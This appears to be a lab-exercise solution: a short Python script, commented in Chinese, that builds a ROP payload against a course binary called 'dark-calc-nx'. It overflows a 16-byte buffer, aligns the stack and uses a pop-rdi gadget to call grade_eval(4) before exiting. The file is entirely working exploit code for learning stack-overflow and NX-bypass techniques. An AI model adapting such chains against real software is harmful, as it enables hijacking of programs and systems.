#!/usr/bin/env python3
"""任务三：ROP（dark-calc-nx：栈不可执行 + ASLR + 非 PIE）

chain:
  [ret]        0x401a34  <- 仅用于栈对齐（否则 printf 里 movaps 崩）
  [pop rdi]    0x401a33  <- __libc_csu_init 尾部 41 5f c3 的中间字节
  [4]                    <- grade_eval 的参数
  [grade_eval] 0x401978  <- 打印 Hope A will be your grade!
  [exit@plt]   0x4016e0
"""
import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


RET = 0x401A34          # ret
POP_RDI = 0x401A33      # pop rdi ; ret
GRADE_EVAL = 0x401978   # grade_eval(4)
EXIT_PLT = 0x4016E0     # exit@plt

payload = b"A" * 0x18            # 填满 expression(16) + saved rbp(8)
payload += p64(RET)              # 栈对齐
payload += p64(POP_RDI)          # pop rdi ; ret
payload += p64(4)                #   -> rdi = 4
payload += p64(GRADE_EVAL)       # 调用 grade_eval
payload += p64(EXIT_PLT)         # 返回后 exit
payload += b"\n"

sys.stdout.buffer.write(payload)
